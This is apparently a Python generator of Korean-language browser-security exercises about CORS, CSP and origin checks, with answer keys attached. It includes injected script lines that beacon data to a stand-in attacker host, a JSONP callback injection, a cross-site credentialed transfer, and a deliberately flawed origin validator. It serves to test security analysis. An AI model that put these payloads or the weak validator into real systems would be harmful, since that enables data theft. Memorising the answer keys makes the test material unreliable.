"""Fifth practical batch: browser boundaries (W09). Browser and server records follow runs in Chromium against local hosts."""
import json
from .base import World, after, at

HM="%H:%M:%S"
J=lambda **k:json.dumps(k,ensure_ascii=False)
P="https://portal.example.invalid"; A="https://api.example.invalid"; EVIL="https://promo.attacker.invalid"

def origins():
    ck="lax,none,site"
    tests=[("O1",f"fetch('{P}/me')","200, 본문 읽음",("GET /me",ck,200)),("O2",f"fetch('{P}:8443/me')","TypeError",("GET /me","-",200)),("O3","fetch('http://portal.example.invalid/me')","TypeError",("GET /me","-",200)),("O4",f"fetch('{A}/me')","TypeError",("GET /me","-",200)),
      ("O5",f"fetch('{A}/me', {{credentials:'include'}})","TypeError",("GET /me",ck,200)),("O6",f"fetch('{A}/ok', {{credentials:'include'}})","200, 본문 읽음",("GET /ok",ck,200)),("O7",f"fetch('{A}/transfer', {{method:'POST', credentials:'include', mode:'no-cors', body:'to=B'}})","오류 없음, 상태 0, 본문 빈 값",("POST /transfer",ck,200)),
      ("O8",f"iframe으로 {P}/frame을 열고 contentDocument 읽기","문서 읽음",("GET /frame",ck,200)),("O9",f"iframe으로 {A}/frame을 열고 contentDocument 읽기","null",("GET /frame",ck,200)),("O10",f"localStorage에 저장한 값을 {A} 화면에서 읽기","없음",None)]
    text="\n".join([f"[시험 화면: {P}/page. 브라우저에서 실행한 코드와 결과]",*[f"{i}  {c}  -> {r}" for i,c,r,_ in tests],"","[서버 로그. 같은 시험에서 서버가 받은 요청과 응답. cookie=요청에 실린 쿠키]",*[f"{i}  {s[0]}  cookie={s[1]}  -> {s[2]}" for i,_,_,s in tests if s],"",
        "[서버 설정]",f"- 응답에 Access-Control-Allow-Origin을 붙이는 곳은 {A}/ok뿐. 값은 {P}이고 Access-Control-Allow-Credentials: true도 붙임","- 쿠키 lax와 none은 각 호스트가 Path=/로 따로 발급. site는 Domain=example.invalid. 모두 Secure이고 SameSite는 lax와 site가 Lax, none이 None","- 앞단 장비는 모든 호스트를 같은 앱으로 전달","",
        "[개발자 의견]","\"O2부터 O5까지는 브라우저가 막았으니 서버에는 아무 영향이 없습니다. 같은 회사 도메인인데 막히는 것은 브라우저 오류입니다.\""])
    return text,dict(tests=tests)

def cors_cases():
    pre="Access to fetch at '{u}' from origin '{o}' has been blocked by CORS policy: "
    rows=[("C1",P,"GET /v1/items",A+"/v1/items","The 'Access-Control-Allow-Origin' header contains multiple values 'https://portal.example.invalid, https://portal.example.invalid', but only one is allowed.",[("GET /v1/items","-",200)]),
      ("C2",P,"GET /v1/me (credentials: include)",A+"/v1/me","The value of the 'Access-Control-Allow-Origin' header in the response must not be the wildcard '*' when the request's credentials mode is 'include'.",[("GET /v1/me","sid",200)]),
      ("C3",P,"PUT /v1/profile (JSON)",A+"/v1/profile","Response to preflight request doesn't pass access control check: It does not have HTTP ok status.",[("OPTIONS /v1/profile","-",401)]),
      ("C4",P,"PUT /v1/address (JSON, 헤더 X-Trace)",A+"/v1/address","Request header field x-trace is not allowed by Access-Control-Allow-Headers in preflight response.",[("OPTIONS /v1/address","-",204)]),
      ("C5",EVIL,"POST /v1/transfer (text/plain, credentials: include)",A+"/v1/transfer","No 'Access-Control-Allow-Origin' header is present on the requested resource.",[("POST /v1/transfer","sid",200)]),
      ("C6",EVIL,"POST /v1/transfer (application/json, credentials: include)",A+"/v1/transfer","Response to preflight request doesn't pass access control check: No 'Access-Control-Allow-Origin' header is present on the requested resource.",[("OPTIONS /v1/transfer","-",200)])]
    text="\n".join(["[브라우저 콘솔. 모두 페이지에서 fetch를 호출했고 결과는 TypeError]",*[f"{i} ({o} 화면) {r}\n   "+pre.format(u=u,o=o)+m for i,o,r,u,m,_ in rows],"","[API 서버 로그]",*[f"{i} {q} Origin={o} cookie={c} -> {s}" for i,o,_,_,_,l in rows for q,c,s in l],"","[이체 원장]",'C5 요청과 같은 시각: from=m-3021 to=B-777 amount=300,000 committed',"","[서버 구성]",
        "- 게이트웨이와 앱이 각각 Access-Control-Allow-Origin을 붙임(C1)","- 인증 미들웨어가 라우터보다 먼저 실행됨","- /v1/transfer는 본문을 콘텐츠 형식과 관계없이 JSON으로 해석. sid 쿠키는 Secure, SameSite=None","",
        "[개발팀 계획]","\"원인은 모두 CORS입니다. Access-Control-Allow-Origin에 요청의 Origin을 그대로 돌려주고 credentials를 허용하면 여섯 건이 한꺼번에 해결됩니다. C5와 C6은 브라우저가 막았으니 걱정하지 않아도 됩니다.\""])
    return text,dict(executed="C5",amount=300000)

CSP_ENF="script-src 'self' https://cdn.example.invalid 'nonce-R4nd'"
CSP_RO="script-src 'nonce-R4nd' 'strict-dynamic'; object-src 'none'; base-uri 'none'; connect-src 'self'; img-src 'self'"
X="https://t.attacker.invalid"

def csp_page():
    page=f'''1  <base href="{X}/">
2  <script>window.S2=1</script>
3  <script nonce="R4nd">window.S3=1</script>
4  <script src="https://cdn.example.invalid/lib.js"></script>
5  <script src="https://cdn.example.invalid/jsonp?callback=window.S5=1;f"></script>
6  <script src="{X}/evil.js"></script>
7  <script nonce="R4nd" src="/static/app.js"></script>
8  <img src="/x" onerror="window.S8=1">
9  <script nonce="R4nd">
10   new Image().src = "{X}/leak?c=1";
11   fetch("{X}/beacon", {{method:"POST", mode:"no-cors", body:"c=1"}});
12 </script>'''
    ev=[("report","base-uri",X+"/"),("enforce","script-src-elem","inline (2행)"),("report","script-src-elem","inline (2행)"),("report","script-src-elem","https://cdn.example.invalid/lib.js"),("report","script-src-elem","https://cdn.example.invalid/jsonp"),("enforce","script-src-elem",X+"/evil.js"),("report","script-src-elem",X+"/evil.js"),("enforce","script-src-attr","inline (8행)"),("report","script-src-attr","inline (8행)"),("report","img-src",X+"/leak"),("report","connect-src",X+"/beacon")]
    text="\n".join(["[시험용 결제 화면의 HTML. 5행의 callback 값과 1, 2, 6, 8행은 공격자가 넣었다고 가정]",page,"","[응답 헤더]","Content-Security-Policy: "+CSP_ENF,"Content-Security-Policy-Report-Only: "+CSP_RO,"","[Chromium에서 연 뒤 securitypolicyviolation 이벤트: disposition, 지시어, 대상]",*[" ".join(x) for x in ev],"","[각 서버가 받은 요청]","cdn.example.invalid GET /lib.js","cdn.example.invalid GET /jsonp?callback=window.S5=1;f","t.attacker.invalid GET /static/app.js","t.attacker.invalid GET /x","t.attacker.invalid GET /leak?c=1","t.attacker.invalid POST /beacon","",
        "[자료]","- cdn의 /jsonp는 callback 값을 그대로 앞에 붙여 JavaScript로 돌려주는 오래된 기능","- 9~12행은 우리 앱의 분석 코드가 공격자의 스크립트에 속아 전송하는 상황을 흉내 낸 것","- 정상 화면에는 4행의 lib.js와 7행의 app.js가 꼭 필요","","[보안 담당자 의견]","\"위반 이벤트가 11건 나왔으니 정책이 공격을 11건 막았습니다. Report-Only 정책을 그대로 강제로 바꾸면 더 안전합니다.\""])
    return text,dict(enforced=3,ran=["3행","4행","5행","7행"])

def csp_reports():
    r=World(9004); t0=at("2026-12-21 00:00:00"); D=lambda d,h,m,s=0:at(f"2026-12-{d:02} {h:02}:{m:02}:{s:02}")
    def rep(t,ip,doc,blocked,direct,disp,src,n=1): r.add(t,f'{t.strftime("%m-%d %H:%M")} {ip} '+J(documentURL=doc,blockedURL=blocked,effectiveDirective=direct,disposition=disp,sourceFile=src)+(f"  x{n}" if n>1 else ""))
    co=P+"/checkout"; w=P+"/static/pay-widget.js"; bad="https://stat.collector.invalid/p"
    rep(D(20,9,12),"192.0.2.88",co,"inline","script-src-elem","enforce","chrome-extension"); rep(D(20,21,40),"198.51.100.61",P+"/","https://ad.isp.invalid/b.js","script-src-elem","enforce","")
    rep(D(21,13,41),"192.0.2.10",co,bad,"connect-src","report",w); rep(D(21,15,2),"198.51.100.8",co,bad,"connect-src","report",w); rep(D(21,16,20),"192.0.2.44",P+"/mypage",bad,"connect-src","enforce",w); rep(D(21,20,55),"198.51.100.31",co,bad,"connect-src","report",w); rep(D(22,8,47),"192.0.2.71",co,bad,"connect-src","report",w)
    rep(D(21,18,5),"203.0.113.200",P+"/admin/export-all","https://bank.invalid/","connect-src","enforce",P+"/static/none.js",400); rep(D(22,11,30),"192.0.2.90",co,"inline","script-src-elem","enforce","chrome-extension")
    pay=[("o-501",D(21,12,58),"3.2.0","카드 입력","승인"),("o-502",D(21,13,25),"3.2.1","카드 입력","승인"),("o-503",D(21,13,40),"3.2.1","카드 입력","승인"),("o-504",D(21,13,52),"3.2.0","카드 입력","승인"),("o-505",D(21,15,1),"3.2.1","카드 입력","거절"),("o-506",D(21,17,33),"3.2.1","간편결제(외부 앱)","승인"),("o-507",D(21,20,54),"3.2.1","카드 입력","승인"),("o-508",D(22,2,10),"3.2.1","카드 입력","입력 뒤 창 닫음"),("o-509",D(22,8,46),"3.2.1","카드 입력","승인"),("o-510",D(22,9,31),"3.2.2","카드 입력","승인"),("o-511",D(22,9,44),"3.2.1","카드 입력","승인")]
    hit=[p[0] for p in pay if p[2]=="3.2.1" and p[3]=="카드 입력"]
    text="\n".join(["[CSP 위반 보고 12/20~12/22. 받은 시각, 보낸 주소, 내용. xN은 같은 내용의 반복]",*r.lines(),"","[결제 화면의 기록. 화면을 연 시각, 그 화면이 불러온 pay-widget.js의 버전, 결제 수단, 결과]",*[f'{o} {t.strftime("%m-%d %H:%M")} widget={v} {m} {s}' for o,t,v,m,s in pay],"","[배포 기록]","12-21 13:20 pay-widget.js 3.2.1 배포. 외부 협력사 계정 vendor-02가 저장소에 직접 올림. 검토 기록 없음","12-22 09:10 3.2.2 배포. 변경 내용: \"통계 전송 오류 수정\"","",
        "[정책]","- /checkout: script-src는 강제. connect-src는 Report-Only로 시험 중","- /mypage: connect-src도 강제","- 우리 서비스에 /admin/export-all과 /static/none.js는 없음. stat.collector.invalid는 계약한 업체가 아님","- 위반 보고 주소는 인증 없이 누구나 보낼 수 있음. 일부 브라우저는 보고를 보내지 않음","- pay-widget.js는 브라우저에 1시간까지 저장됨","","[1차 검토 의견]","\"보고 수가 가장 많은 /admin/export-all이 진짜 공격입니다. stat.collector.invalid는 CSP가 차단해 기록이 남은 것이고 통계 오류로 이미 고쳤으니 종료합니다.\""])
    return text,dict(hit=hit,count=len(hit))

ORIGIN_CODE='''def allowed(origin):
    if origin.endswith("example.invalid"):
        return True
    if re.match(r"https://portal.partner.invalid", origin):
        return True
    return origin in ("null", "http://localhost:3000")

@app.after_request
def cors(resp):
    origin = request.headers.get("Origin", "")
    if origin and allowed(origin):
        resp.headers["Access-Control-Allow-Origin"] = origin
        resp.headers["Access-Control-Allow-Credentials"] = "true"
    return resp'''
ORIGINS=["https://portal.example.invalid","https://admin.example.invalid","https://portal.partner.invalid","http://portal.example.invalid","https://old.example.invalid","https://evil-example.invalid","https://portal.partner.invalid.evil.invalid","https://portalXpartner.invalid","https://portal.example.invalid.evil.invalid","null","http://localhost:3000","https://news.other.invalid"]
GOOD=ORIGINS[:3]

def origin_check():
    w=World(9005); t0=at("2026-12-23 19:00:00")
    for s,ip,o,p,c,cache in ((4,"192.0.2.10",GOOD[0],"/me","sid(m-4410)","-"),(15,"198.51.100.8","https://evil-example.invalid","/me","sid(m-5120)","-"),(16,"198.51.100.8","https://evil-example.invalid","/me/cards","sid(m-5120)","-"),(31,"192.0.2.44","null","/me","sid(m-6001)","-"),(48,"192.0.2.71","https://news.other.invalid","/me","sid(m-7702)","-"),(60,"192.0.2.10",GOOD[0],"/notices","-","MISS"),(75,"198.51.100.31",GOOD[1],"/notices","-","HIT")):
        t=after(t0,s); acao={"HIT":GOOD[0]}.get(cache) or (o if o!="https://news.other.invalid" else "없음"); w.add(t,f"{t.strftime(HM)} {ip} GET {p} Origin={o} cookie={c} -> 200 cache={cache} ACAO={acao}")
    text="\n".join(["[cors.py]",ORIGIN_CODE,"","[API 로그 12/23 19:00. ACAO=응답의 Access-Control-Allow-Origin]",*w.lines(),"","[시험할 Origin]",*[f"{i}. {o}" for i,o in enumerate(ORIGINS,1)],"","[자료]","- 허용해야 할 출처는 1, 2, 3번뿐. 모두 https","- sid 쿠키는 SameSite=None이라 다른 사이트에서 보낸 요청에도 실림. /me와 /me/cards는 회원의 이름, 전화번호, 카드 끝 네 자리를 돌려줌","- old.example.invalid는 2023년에 문 닫은 이벤트 화면. DNS는 해지된 외부 호스팅을 아직 가리킴","- /notices는 CDN에 저장되며 캐시 키는 주소만 사용. 19:01:15 요청을 보낸 관리자 화면에서 CORS 오류 발생","",
        "[시험 담당자 의견]","\"portal에서 정상으로 읽히고 news.other.invalid는 막히므로 허용 출처 검증이 올바르게 동작합니다. API에 로그인도 필요하니 문제없습니다.\""])
    return text,dict(leaked=["m-5120","m-6001"])

def build():
    return {"WAF-W09-001":origins(),"WAF-W09-002":cors_cases(),"WAF-W09-003":csp_page(),"WAF-W09-004":csp_reports(),"WAF-W09-005":origin_check()}
